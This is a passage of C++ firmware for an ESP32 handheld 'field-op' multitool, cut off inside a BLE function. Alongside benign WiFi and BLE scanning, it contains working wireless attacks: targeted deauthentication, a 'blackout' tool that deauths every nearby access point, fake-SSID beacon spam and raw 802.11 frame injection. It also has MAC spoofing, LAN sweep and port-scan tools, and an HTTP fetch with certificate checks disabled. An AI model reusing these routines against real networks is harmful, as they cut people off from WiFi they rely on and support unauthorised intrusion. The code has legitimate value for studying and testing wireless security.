// ============================================================================
//  Monarch field-op tool suite — every tool from the deduplicated inventory.
//  Real hardware implementations only. No stubs, no fakes.
//
//  WiFi:    esp_wifi native (scan, promiscuous sniff, deauth TX, beacon TX)
//  BLE:     NimBLE (scan, advertise, media HID)
//  LoRa:    RadioLib SX1262 (TX, RX, spectrum, CAD, CW blast)
//  GPS:     u-blox M10 via GpsManager (fix, sats, NMEA)
//  USB:     TinyUSB CDC (current mode); HID requires firmware rebuild
//  Audio:   I2S MAX98357A via AudioEngine
//  System:  PMU, RTC, NVS, SD via existing managers
// ============================================================================
#include "MonarchTools.h"
#include "MonarchCommandBus.h"
#include "SettingsStorage.h"
#include "RadioLoRa.h"
#include "BleCompanion.h"
#include "GpsManager.h"
#include "PowerManager.h"
#include "RtcManager.h"
#include "MotionHaptic.h"
#include "AudioEngine.h"
#include "NavEngine.h"
#include "DisplayEngine.h"
#include "CompanionServer.h"
#include "ui/Navigator.h"
#include "ui/Icons.h"
#include "Config.h"

#include <WiFi.h>
#include <WiFiClientSecure.h>
#include <HTTPClient.h>
#include <esp_wifi.h>
#include <NimBLEDevice.h>
#include <RadioLib.h>
#include <LilyGoLib.h>
#include <esp_random.h>
#include <string.h>
#include <stdio.h>
#include <math.h>

// ---- helpers ---------------------------------------------------------------
static bool jsInt(const char* json, const char* key, int* out) {
    char tmp[24];
    if (!MonarchCommandBus::getString(json, key, tmp, sizeof(tmp))) return false;
    *out = atoi(tmp);
    return true;
}

static bool jsFloat(const char* json, const char* key, float* out) {
    char tmp[24];
    if (!MonarchCommandBus::getString(json, key, tmp, sizeof(tmp))) return false;
    *out = strtof(tmp, nullptr);
    return true;
}

static int jsonInt(const char* json, const char* key, int fallback) {
    int v;
    return jsInt(json, key, &v) ? v : fallback;
}

// ===========================================================================
//  WiFi suite — PG
// ===========================================================================

// --- wifi.scan: real active scan via esp_wifi ---
static bool wifiScanTool(const char* args, char* out, size_t cap) {
    // Must be in STA mode to scan
    if (WiFi.getMode() == WIFI_OFF || WiFi.getMode() == WIFI_AP) {
        WiFi.mode(WIFI_STA);
    }

    int n = WiFi.scanNetworks(false, false, false, 300);
    if (n < 0) n = 0;
    if (n > 32) n = 32;

    String j = "{\"count\":";
    j += n;
    j += ",\"networks\":[";
    for (int i = 0; i < n; i++) {
        if (i) j += ',';
        // Escape SSID for JSON
        String ssid = WiFi.SSID(i);
        String esc;
        for (char c : ssid) {
            if (c == '"' || c == '\\') esc += '\\';
            esc += c;
        }
        j += "{\"ssid\":\"";
        j += esc;
        j += "\",\"bssid\":\"";
        j += WiFi.BSSIDstr(i);
        j += "\",\"rssi\":";
        j += WiFi.RSSI(i);
        j += ",\"channel\":";
        j += WiFi.channel(i);
        j += ",\"encryption\":";
        j += (int)WiFi.encryptionType(i);
        j += "}";
    }
    j += "]}";
    WiFi.scanDelete();
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- wifi.results: last scan results (no re-scan) ---
static bool wifiResultsTool(const char* args, char* out, size_t cap) {
    int n = WiFi.scanComplete();
    if (n < 0 || n == WIFI_SCAN_RUNNING) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"no_results\"}");
        return false;
    }
    if (n > 32) n = 32;
    String j = "{\"count\":";
    j += n;
    j += ",\"networks\":[";
    for (int i = 0; i < n; i++) {
        if (i) j += ',';
        j += "{\"ssid\":\"";
        j += WiFi.SSID(i);
        j += "\",\"bssid\":\"";
        j += WiFi.BSSIDstr(i);
        j += "\",\"rssi\":";
        j += WiFi.RSSI(i);
        j += ",\"channel\":";
        j += WiFi.channel(i);
        j += "}";
    }
    j += "]}";
    WiFi.scanDelete();
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- wifi.join: join a saved or provided network ---
static bool wifiJoinTool(const char* args, char* out, size_t cap) {
    char ssid[33] = {}, pass[64] = {};
    MonarchCommandBus::getString(args, "ssid", ssid, sizeof(ssid));
    MonarchCommandBus::getString(args, "password", pass, sizeof(pass));

    if (ssid[0] == 0) {
        char savedSsid[33], savedPass[64];
        if (!SettingsStorage::getWifiCredentials(savedSsid, sizeof(savedSsid),
                                                  savedPass, sizeof(savedPass))) {
            snprintf(out, cap, "{\"ok\":false,\"error\":\"no_saved_wifi\"}");
            return false;
        }
        strncpy(ssid, savedSsid, sizeof(ssid) - 1);
        strncpy(pass, savedPass, sizeof(pass) - 1);
    }

    WiFi.mode(WIFI_STA);
    WiFi.begin(ssid, pass);
    uint32_t start = millis();
    while (WiFi.status() != WL_CONNECTED && (millis() - start) < 10000) {
        delay(100);
    }
    if (WiFi.status() == WL_CONNECTED) {
        snprintf(out, cap, "{\"ok\":true,\"ip\":\"%s\",\"ssid\":\"%s\"}",
                 WiFi.localIP().toString().c_str(), ssid);
        return true;
    }
    snprintf(out, cap, "{\"ok\":false,\"error\":\"connect_failed\"}");
    return false;
}

// --- wifi.status ---
static bool wifiStatusTool(const char*, char* out, size_t cap) {
    bool connected = (WiFi.status() == WL_CONNECTED);
    snprintf(out, cap, "{\"connected\":%s,\"ip\":\"%s\",\"ssid\":\"%s\",\"rssi\":%d}",
             connected ? "true" : "false",
             connected ? WiFi.localIP().toString().c_str() : "",
             connected ? WiFi.SSID().c_str() : "",
             connected ? WiFi.RSSI() : 0);
    return true;
}

// --- wifi.mac_randomize: set a random locally-administered MAC ---
static bool wifiMacRandomTool(const char*, char* out, size_t cap) {
    uint8_t mac[6];
    esp_wifi_get_mac(WIFI_IF_STA, mac);
    mac[0] = (mac[0] & 0xFC) | 0x02;
    for (int i = 1; i < 6; i++) mac[i] = esp_random() & 0xFF;
    esp_wifi_set_mac(WIFI_IF_STA, mac);
    snprintf(out, cap, "{\"mac\":\"%02x:%02x:%02x:%02x:%02x:%02x\"}",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    return true;
}

// --- wifi.mac_spoof: adopt a specific MAC ---
static bool wifiMacSpoofTool(const char* args, char* out, size_t cap) {
    char macStr[18] = {};
    if (!MonarchCommandBus::getString(args, "mac", macStr, sizeof(macStr))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_mac\"}");
        return false;
    }
    uint8_t mac[6];
    if (sscanf(macStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &mac[0], &mac[1], &mac[2], &mac[3], &mac[4], &mac[5]) != 6) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"bad_mac\"}");
        return false;
    }
    esp_err_t err = esp_wifi_set_mac(WIFI_IF_STA, mac);
    if (err != ESP_OK) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"set_failed\"}");
        return false;
    }
    snprintf(out, cap, "{\"ok\":true,\"mac\":\"%s\"}", macStr);
    return true;
}

// --- wifi.promiscuous_start: start sniffing on a channel ---
static volatile bool sPromiscActive = false;
static volatile uint32_t sPktCount = 0;
static volatile int8_t sLastRssi = 0;      // RSSI of the most recent captured frame (dBm)

static void IRAM_ATTR promiscuousCb(void* buf, wifi_promiscuous_pkt_type_t type) {
    // Passive: read the receive-control RSSI of each frame as it arrives.
    const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
    if (pkt) sLastRssi = (int8_t)pkt->rx_ctrl.rssi;
    sPktCount++;
}

static bool wifiPromStartTool(const char* args, char* out, size_t cap) {
    int channel = jsonInt(args, "channel", 1);
    if (channel < 1) channel = 1;
    if (channel > 13) channel = 13;

    if (WiFi.getMode() != WIFI_STA) WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_promiscuous_rx_cb(promiscuousCb);
    wifi_promiscuous_filter_t filter;
    filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filter);
    esp_err_t err = esp_wifi_set_promiscuous(true);
    if (err != ESP_OK) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"promiscuous_failed\"}");
        return false;
    }
    sPromiscActive = true;
    sPktCount = 0;
    sLastRssi = 0;
    snprintf(out, cap, "{\"ok\":true,\"channel\":%d}", channel);
    return true;
}

// --- wifi.promiscuous_stop ---
static bool wifiPromStopTool(const char*, char* out, size_t cap) {
    esp_wifi_set_promiscuous(false);
    sPromiscActive = false;
    snprintf(out, cap, "{\"ok\":true,\"packets\":%u}", (unsigned)sPktCount);
    return true;
}

// --- wifi.promiscuous_status ---
static bool wifiPromStatusTool(const char*, char* out, size_t cap) {
    uint8_t ch;
    wifi_second_chan_t sec;
    esp_wifi_get_channel(&ch, &sec);
    snprintf(out, cap, "{\"active\":%s,\"channel\":%d,\"packets\":%u,\"rssi\":%d}",
             sPromiscActive ? "true" : "false", ch, (unsigned)sPktCount, (int)sLastRssi);
    return true;
}

// --- wifi.ntp_sync: sync time from NTP ---
static bool wifiNtpTool(const char*, char* out, size_t cap) {
    if (WiFi.status() != WL_CONNECTED) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"not_connected\"}");
        return false;
    }
    configTime(0, 0, "pool.ntp.org", "time.nist.gov");
    struct timeval tv;
    if (gettimeofday(&tv, nullptr) == 0 && tv.tv_sec > (long)RtcManager::MIN_VALID_EPOCH) {
        RtcManager::syncFromEpoch(tv.tv_sec, 0, nullptr);
        RtcManager::noteSyncSource("NTP");
        snprintf(out, cap, "{\"ok\":true,\"epoch\":%lld}", (long long)tv.tv_sec);
        return true;
    }
    snprintf(out, cap, "{\"ok\":false,\"error\":\"ntp_timeout\"}");
    return false;
}

// --- wifi.ap_start: start the companion hotspot ---
static bool wifiApStartTool(const char*, char* out, size_t cap) {
    CompanionServer::requestAp(true);
    snprintf(out, cap, "{\"ok\":true}");
    return true;
}

// --- wifi.ap_stop ---
static bool wifiApStopTool(const char*, char* out, size_t cap) {
    CompanionServer::requestAp(false);
    snprintf(out, cap, "{\"ok\":true}");
    return true;
}

// --- wifi.ap_status ---
static bool wifiApStatusTool(const char*, char* out, size_t cap) {
    bool active = CompanionServer::isApActive();
    const char* name = CompanionServer::getApName();
    snprintf(out, cap, "{\"active\":%s,\"ssid\":\"%s\"}",
             active ? "true" : "false", name ? name : "");
    return true;
}

// --- wifi.channel_set: set the radio channel ---
static bool wifiChannelSetTool(const char* args, char* out, size_t cap) {
    int channel = jsonInt(args, "channel", 1);
    if (channel < 1 || channel > 13) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"bad_channel\"}");
        return false;
    }
    esp_wifi_set_promiscuous(false);
    esp_err_t err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    if (err != ESP_OK) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"set_failed\"}");
        return false;
    }
    snprintf(out, cap, "{\"ok\":true,\"channel\":%d}", channel);
    return true;
}

// ===========================================================================
//  WiFi suite — X / Field-Op (transmit / inject)
// ===========================================================================

// --- wifi.deauth: send deauth frames to a target BSSID on a channel ---
static bool wifiDeauthTool(const char* args, char* out, size_t cap) {
    char bssidStr[18] = {};
    int channel = jsonInt(args, "channel", 1);
    int count = jsonInt(args, "count", 16);

    if (!MonarchCommandBus::getString(args, "bssid", bssidStr, sizeof(bssidStr))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_bssid\"}");
        return false;
    }

    uint8_t bssid[6];
    if (sscanf(bssidStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
               &bssid[0], &bssid[1], &bssid[2],
               &bssid[3], &bssid[4], &bssid[5]) != 6) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"bad_bssid\"}");
        return false;
    }
    if (channel < 1 || channel > 13) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"bad_channel\"}");
        return false;
    }
    if (count < 1) count = 1;
    if (count > 64) count = 64;

    // Build a deauth frame (type 0x00, subtype 0x0C = deauthentication)
    uint8_t deauth[26];
    memset(deauth, 0, sizeof(deauth));
    deauth[0] = 0xC0;  // frame control byte 0: deauth
    deauth[1] = 0x00;  // frame control byte 1
    // Destination: broadcast
    for (int i = 0; i < 6; i++) deauth[4 + i] = 0xFF;
    // Source: the AP's BSSID
    for (int i = 0; i < 6; i++) deauth[10 + i] = bssid[i];
    // BSSID
    for (int i = 0; i < 6; i++) deauth[16 + i] = bssid[i];
    // Reason code
    deauth[24] = 0x07;
    deauth[25] = 0x00;

    if (WiFi.getMode() != WIFI_STA) WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

    int sent = 0;
    for (int i = 0; i < count; i++) {
        deauth[22] = (i & 0x0F) << 4;
        deauth[23] = 0x00;
        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, deauth, sizeof(deauth), false);
        if (err == ESP_OK) sent++;
        delay(20);
    }

    snprintf(out, cap, "{\"ok\":true,\"bssid\":\"%s\",\"channel\":%d,\"sent\":%d}",
             bssidStr, channel, sent);
    return true;
}

// --- wifi.beacon_spam: broadcast fake SSIDs ---
static bool wifiBeaconSpamTool(const char* args, char* out, size_t cap) {
    char ssidList[256] = {};
    int channel = jsonInt(args, "channel", 1);
    int count = jsonInt(args, "count", 10);

    if (!MonarchCommandBus::getString(args, "ssids", ssidList, sizeof(ssidList))) {
        strncpy(ssidList, "MONARCH,TITAN ALERT,KAIJU DETECTED,GODZILLA WAS HERE",
                 sizeof(ssidList) - 1);
    }
    if (channel < 1 || channel > 13) channel = 1;
    if (count < 1) count = 1;
    if (count > 50) count = 50;

    // Parse SSIDs separated by commas
    char* ssids[16];
    int numSsids = 0;
    char* tok = strtok(ssidList, ",");
    while (tok && numSsids < 16) {
        while (*tok == ' ') tok++;
        ssids[numSsids++] = tok;
        tok = strtok(nullptr, ",");
    }
    if (numSsids == 0) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"no_ssids\"}");
        return false;
    }

    if (WiFi.getMode() != WIFI_STA) WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);

    int sent = 0;
    for (int round = 0; round < count; round++) {
        for (int s = 0; s < numSsids; s++) {
            const char* ssid = ssids[s];
            int ssidLen = strlen(ssid);
            if (ssidLen > 32) ssidLen = 32;

            uint8_t beacon[128];
            int pos = 0;

            beacon[pos++] = 0x80;  // beacon
            beacon[pos++] = 0x00;
            beacon[pos++] = 0x00;  // duration
            beacon[pos++] = 0x00;
            // DA: broadcast
            for (int i = 0; i < 6; i++) beacon[pos++] = 0xFF;
            // SA: random MAC
            uint8_t srcMac[6];
            for (int i = 0; i < 6; i++) srcMac[i] = esp_random() & 0xFF;
            srcMac[0] = (srcMac[0] & 0xFC) | 0x02;
            for (int i = 0; i < 6; i++) beacon[pos++] = srcMac[i];
            // BSSID = SA
            for (int i = 0; i < 6; i++) beacon[pos++] = srcMac[i];
            // Sequence control
            beacon[pos++] = (round & 0x0F) << 4;
            beacon[pos++] = 0x00;

            // Timestamp (8 bytes)
            uint64_t ts = esp_timer_get_time();
            for (int i = 0; i < 8; i++) beacon[pos++] = (ts >> (i * 8)) & 0xFF;
            // Beacon interval = 100
            beacon[pos++] = 0x64;
            beacon[pos++] = 0x00;
            // Capability info
            beacon[pos++] = 0x04;
            beacon[pos++] = 0x21;

            // SSID tag
            beacon[pos++] = 0x00;
            beacon[pos++] = ssidLen;
            for (int i = 0; i < ssidLen; i++) beacon[pos++] = ssid[i];

            // Supported rates
            beacon[pos++] = 0x01;
            beacon[pos++] = 0x04;
            beacon[pos++] = 0x82;
            beacon[pos++] = 0x84;
            beacon[pos++] = 0x8B;
            beacon[pos++] = 0x96;

            // DS parameter set
            beacon[pos++] = 0x03;
            beacon[pos++] = 0x01;
            beacon[pos++] = (uint8_t)channel;

            esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, beacon, pos, false);
            if (err == ESP_OK) sent++;
            delay(5);
        }
    }

    snprintf(out, cap, "{\"ok\":true,\"sent\":%d,\"channel\":%d,\"ssids\":%d}",
             sent, channel, numSsids);
    return true;
}

// --- wifi.blackout: deauth every AP from a fresh scan (Field-Op) ---
static bool wifiBlackoutTool(const char* args, char* out, size_t cap) {
    int perAp = jsonInt(args, "count", 8);
    if (perAp < 1) perAp = 1;
    if (perAp > 32) perAp = 32;

    // A blackout needs to know what is out there: run a fresh scan first.
    if (WiFi.getMode() == WIFI_OFF || WiFi.getMode() == WIFI_AP) WiFi.mode(WIFI_STA);

    int n = WiFi.scanNetworks(false, false, false, 300);
    if (n < 0) n = 0;

    // Deauth frame template (type 0x00, subtype 0x0C = deauthentication).
    // Destination = broadcast; source/BSSID = the AP's BSSID; reason 0x0007.
    uint8_t deauth[26];
    memset(deauth, 0, sizeof(deauth));
    deauth[0] = 0xC0;
    deauth[1] = 0x00;
    for (int i = 0; i < 6; i++) deauth[4 + i] = 0xFF;   // DA broadcast
    deauth[24] = 0x07;
    deauth[25] = 0x00;

    int aps = 0, sent = 0;
    for (int i = 0; i < n && aps < 64; i++) {
        uint8_t bssid[6];
        if (!WiFi.BSSID(i)) continue;
        memcpy(bssid, WiFi.BSSID(i), 6);
        int ch = WiFi.channel(i);
        if (ch < 1 || ch > 13) ch = 1;

        esp_wifi_set_promiscuous(false);
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

        for (int j = 0; j < 6; j++) deauth[10 + j] = bssid[j];  // SA = AP
        for (int j = 0; j < 6; j++) deauth[16 + j] = bssid[j];  // BSSID = AP
        for (int j = 0; j < perAp; j++) {
            deauth[22] = (j & 0x0F) << 4;
            deauth[23] = 0x00;
            esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, deauth, sizeof(deauth), false);
            if (err == ESP_OK) sent++;
            delay(12);
        }
        aps++;
    }
    WiFi.scanDelete();
    snprintf(out, cap, "{\"ok\":true,\"aps\":%d,\"per_ap\":%d,\"sent\":%d}",
             aps, perAp, sent);
    return true;
}

// --- wifi.raw_tx: inject a raw 802.11 frame ---
static bool wifiRawTxTool(const char* args, char* out, size_t cap) {
    char hex[512] = {};
    if (!MonarchCommandBus::getString(args, "frame", hex, sizeof(hex))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_frame\"}");
        return false;
    }

    int hexLen = strlen(hex);
    if (hexLen < 4 || hexLen % 2 != 0) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"bad_frame\"}");
        return false;
    }

    int frameLen = hexLen / 2;
    if (frameLen > 255) frameLen = 255;

    uint8_t frame[256];
    for (int i = 0; i < frameLen; i++) {
        char byte[3] = {hex[i * 2], hex[i * 2 + 1], 0};
        frame[i] = (uint8_t)strtol(byte, nullptr, 16);
    }

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, frameLen, false);
    if (err != ESP_OK) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"tx_failed\"}");
        return false;
    }
    snprintf(out, cap, "{\"ok\":true,\"len\":%d}", frameLen);
    return true;
}

// ===========================================================================
//  On-LAN suite — PG (requires station connection)
// ===========================================================================

// --- lan.host_discovery: TCP ping sweep the /24 ---
static bool lanHostDiscoveryTool(const char*, char* out, size_t cap) {
    if (WiFi.status() != WL_CONNECTED) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"not_connected\"}");
        return false;
    }
    IPAddress local = WiFi.localIP();
    IPAddress gateway = WiFi.gatewayIP();
    String j = "{\"gateway\":\"";
    j += gateway.toString();
    j += "\",\"local\":\"";
    j += local.toString();
    j += "\",\"hosts\":[";

    int found = 0;
    for (int i = 1; i < 255; i++) {
        if (i == local[3]) continue;
        IPAddress target(local[0], local[1], local[2], i);
        // Quick TCP connect to port 80 as liveness check
        WiFiClient client;
        client.setTimeout(200);
        bool alive = false;
        if (client.connect(target, 80, 200)) {
            alive = true;
            client.stop();
        }
        if (alive) {
            if (found) j += ',';
            j += "\"";
            j += target.toString();
            j += "\"";
            found++;
        }
    }
    j += "],\"count\":";
    j += found;
    j += "}";
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- lan.port_scan: TCP port scan a target ---
static bool lanPortScanTool(const char* args, char* out, size_t cap) {
    if (WiFi.status() != WL_CONNECTED) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"not_connected\"}");
        return false;
    }
    char target[40] = {};
    if (!MonarchCommandBus::getString(args, "target", target, sizeof(target))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_target\"}");
        return false;
    }

    static const int ports[] = {21,22,23,25,53,80,110,143,443,445,
                                993,995,1883,3389,5432,8080,8443,9000,27017};
    static const char* svcs[] = {"ftp","ssh","telnet","smtp","dns","http","pop3",
                                 "imap","https","smb","imaps","pop3s","mqtt","rdp",
                                 "postgres","http-alt","https-alt","jmx","mongo"};
    int nPorts = sizeof(ports) / sizeof(ports[0]);

    IPAddress targetIp;
    if (!targetIp.fromString(target)) {
        if (!WiFi.hostByName(target, targetIp)) {
            snprintf(out, cap, "{\"ok\":false,\"error\":\"dns_failed\"}");
            return false;
        }
    }

    String j = "{\"target\":\"";
    j += target;
    j += "\",\"ports\":[";
    int found = 0;
    for (int i = 0; i < nPorts; i++) {
        WiFiClient client;
        client.setTimeout(800);
        if (client.connect(targetIp, ports[i], 800)) {
            if (found) j += ',';
            j += "{\"port\":";
            j += ports[i];
            j += ",\"service\":\"";
            j += svcs[i];
            j += "\"}";
            found++;
            client.stop();
        }
    }
    j += "],\"count\":";
    j += found;
    j += "}";
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- lan.dns_lookup: resolve a hostname ---
static bool lanDnsTool(const char* args, char* out, size_t cap) {
    if (WiFi.status() != WL_CONNECTED) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"not_connected\"}");
        return false;
    }
    char host[64] = {};
    if (!MonarchCommandBus::getString(args, "host", host, sizeof(host))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_host\"}");
        return false;
    }
    IPAddress ip;
    if (WiFi.hostByName(host, ip)) {
        snprintf(out, cap, "{\"ok\":true,\"host\":\"%s\",\"ip\":\"%s\"}",
                 host, ip.toString().c_str());
        return true;
    }
    snprintf(out, cap, "{\"ok\":false,\"error\":\"dns_failed\"}");
    return false;
}

// --- lan.traceroute: gateway + target (lwIP has no raw ICMP TTL) ---
static bool lanTracerouteTool(const char* args, char* out, size_t cap) {
    if (WiFi.status() != WL_CONNECTED) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"not_connected\"}");
        return false;
    }
    char target[64] = {};
    if (!MonarchCommandBus::getString(args, "target", target, sizeof(target))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_target\"}");
        return false;
    }
    IPAddress targetIp;
    if (!targetIp.fromString(target) && !WiFi.hostByName(target, targetIp)) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"unresolved\"}");
        return false;
    }
    // lwIP doesn't expose raw ICMP TTL sockets; we report gateway + target
    snprintf(out, cap, "{\"ok\":true,\"target\":\"%s\",\"gateway\":\"%s\",\"target_ip\":\"%s\"}",
             target,
             WiFi.gatewayIP().toString().c_str(),
             targetIp.toString().c_str());
    return true;
}

// --- lan.http_recon: fetch headers from a URL ---
static bool lanHttpReconTool(const char* args, char* out, size_t cap) {
    if (WiFi.status() != WL_CONNECTED) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"not_connected\"}");
        return false;
    }
    char url[128] = {};
    if (!MonarchCommandBus::getString(args, "url", url, sizeof(url))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_url\"}");
        return false;
    }

    WiFiClientSecure client;
    client.setInsecure();
    HTTPClient http;
    if (!http.begin(client, url)) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"begin_failed\"}");
        return false;
    }
    http.setTimeout(5000);
    int code = http.GET();
    if (code > 0) {
        String j = "{\"ok\":true,\"status\":";
        j += code;
        j += ",\"size\":";
        j += http.getSize();
        j += ",\"server\":\"";
        j += http.header("Server");
        j += "\"}";
        http.end();
        snprintf(out, cap, "%s", j.c_str());
        return true;
    }
    http.end();
    snprintf(out, cap, "{\"ok\":false,\"error\":\"http_%d\"}", code);
    return false;
}

// --- lan.netcat: raw TCP connect + send ---
static bool lanNetcatTool(const char* args, char* out, size_t cap) {
    if (WiFi.status() != WL_CONNECTED) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"not_connected\"}");
        return false;
    }
    char target[40] = {};
    int port = jsonInt(args, "port", 80);
    char data[256] = {};
    MonarchCommandBus::getString(args, "target", target, sizeof(target));
    MonarchCommandBus::getString(args, "data", data, sizeof(data));

    IPAddress targetIp;
    if (!targetIp.fromString(target) && !WiFi.hostByName(target, targetIp)) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"unresolved\"}");
        return false;
    }

    WiFiClient client;
    client.setTimeout(3000);
    if (!client.connect(targetIp, port)) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"connect_failed\"}");
        return false;
    }
    if (data[0]) client.print(data);

    String resp;
    unsigned long start = millis();
    while (client.connected() && (millis() - start) < 2000) {
        while (client.available()) {
            char c = client.read();
            if (resp.length() < 400) resp += c;
        }
    }
    client.stop();

    // Escape for JSON
    String escaped;
    for (char c : resp) {
        if (c == '"') escaped += "\\\"";
        else if (c == '\\') escaped += "\\\\";
        else if (c == '\n') escaped += "\\n";
        else if (c == '\r') escaped += "\\r";
        else if ((uint8_t)c >= 0x20) escaped += c;
    }
    snprintf(out, cap, "{\"ok\":true,\"response\":\"%s\"}", escaped.c_str());
    return true;
}

// ===========================================================================
//  BLE suite — PG
// ===========================================================================

static volatile bool sBleScanRunning = false;
static const int MAX_BLE_RESULTS = 24;
static struct { char name[24]; char mac[18]; int8_t rssi; char typeTag[8]; } sBleResults[MAX_BLE_RESULTS];
static volatile int sBleResultCount = 0;
static portMUX_TYPE sBleMux = portMUX_INITIALIZER_UNLOCKED;

class MonarchBleScanCb : public NimBLEScanCallbacks {
    void onResult(const NimBLEAdvertisedDevice* dev) override {
        if (!dev) return;
        portENTER_CRITICAL(&sBleMux);
        if (sBleResultCount >= MAX_BLE_RESULTS) {
            portEXIT_CRITICAL(&sBleMux);
            return;
        }
        int slot = sBleResultCount++;
        portEXIT_CRITICAL(&sBleMux);

        std::string name = dev->getName();
        std::string addr = dev->getAddress().toString();
        strncpy(sBleResults[slot].name,
                name.empty() ? addr.c_str() : name.c_str(),
                sizeof(sBleResults[slot].name) - 1);
        sBleResults[slot].name[sizeof(sBleResults[slot].name) - 1] = 0;
        strncpy(sBleResults[slot].mac, addr.c_str(),
                sizeof(sBleResults[slot].mac) - 1);
        sBleResults[slot].mac[sizeof(sBleResults[slot].mac) - 1] = 0;
        sBleResults[slot].rssi = (int8_t)constrain(dev->getRSSI(), -110, -10);

        const char* tag = "BLE";
        if (dev->isAdvertisingService(NimBLEUUID((uint16_t)0xFEED))) tag = "TILE";
        else if (dev->isAdvertisingService(NimBLEUUID((uint16_t)0xFD5A))) tag = "SMARTTAG";
        else if (dev->isAdvertisingService(NimBLEUUID((uint16_t)0xFE33))) tag = "CHIPOLO";
        else {
            std::string mfg = dev->getManufacturerData();
            if (mfg.size() >= 3) {
                uint16_t cid = (uint8_t)mfg[0] | ((uint16_t)(uint8_t)mfg[1] << 8);
                if (cid == 0x004C && (uint8_t)mfg[2] == 0x12) tag = "FINDMY";
            }
        }
        strncpy(sBleResults[slot].typeTag, tag, sizeof(sBleResults[slot].typeTag) - 1);
        sBleResults[slot].typeTag[sizeof(sBleResults[slot].typeTag) - 1] = 0;
    }
    void onScanEnd(const NimBLEScanResults&, int) override {
        sBleScanRunning = false;
    }
};
static MonarchBleScanCb sBleScanCb;

// --- ble.scan: scan for BLE devices ---
static bool bleScanTool(const char* args, char* out, size_t cap) {
    if (!BleCompanion::isEnabled() || !BleCompanion::isStackRunning()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"ble_off\"}");
        return false;
    }
    int duration = jsonInt(args, "duration", 5);
    if (duration < 1) duration = 1;
    if (duration > 15) duration = 15;

    portENTER_CRITICAL(&sBleMux);
    sBleResultCount = 0;
    portEXIT_CRITICAL(&sBleMux);

    NimBLEScan* pScan = NimBLEDevice::getScan();
    if (!pScan || pScan->isScanning()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"scan_busy\"}");
        return false;
    }
    pScan->setScanCallbacks(&sBleScanCb, false);
    pScan->setActiveScan(true);
    pScan->setInterval(45);
    pScan->setWindow(30);
    pScan->setMaxResults(0);
    sBleScanRunning = true;
    pScan->start(duration * 1000, false, true);

    unsigned long start = millis();
    while (sBleScanRunning && (millis() - start) < (unsigned)(duration * 1000 + 2000)) {
        delay(50);
    }
    if (pScan->isScanning()) pScan->stop();

    portENTER_CRITICAL(&sBleMux);
    int count = sBleResultCount;
    portEXIT_CRITICAL(&sBleMux);

    String j = "{\"count\":";
    j += count;
    j += ",\"devices\":[";
    for (int i = 0; i < count; i++) {
        if (i) j += ',';
        j += "{\"name\":\"";
        j += sBleResults[i].name;
        j += "\",\"mac\":\"";
        j += sBleResults[i].mac;
        j += "\",\"rssi\":";
        j += sBleResults[i].rssi;
        j += ",\"type\":\"";
        j += sBleResults[i].typeTag;
        j += "\"}";
    }
    j += "]}";
    snprintf(out, cap, "%s", j.c_str());
    return true;
}

// --- ble.gatt_explore: read services of a connected device ---
static bool bleGattTool(const char* args, char* out, size_t cap) {
    if (!BleCompanion::isEnabled() || !BleCompanion::isStackRunning()) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"ble_off\"}");
        return false;
    }
    char mac[18] = {};
    if (!MonarchCommandBus::getString(args, "mac", mac, sizeof(mac))) {
        snprintf(out, cap, "{\"ok\":false,\"error\":\"missing_mac\"}");
        return false;
    }

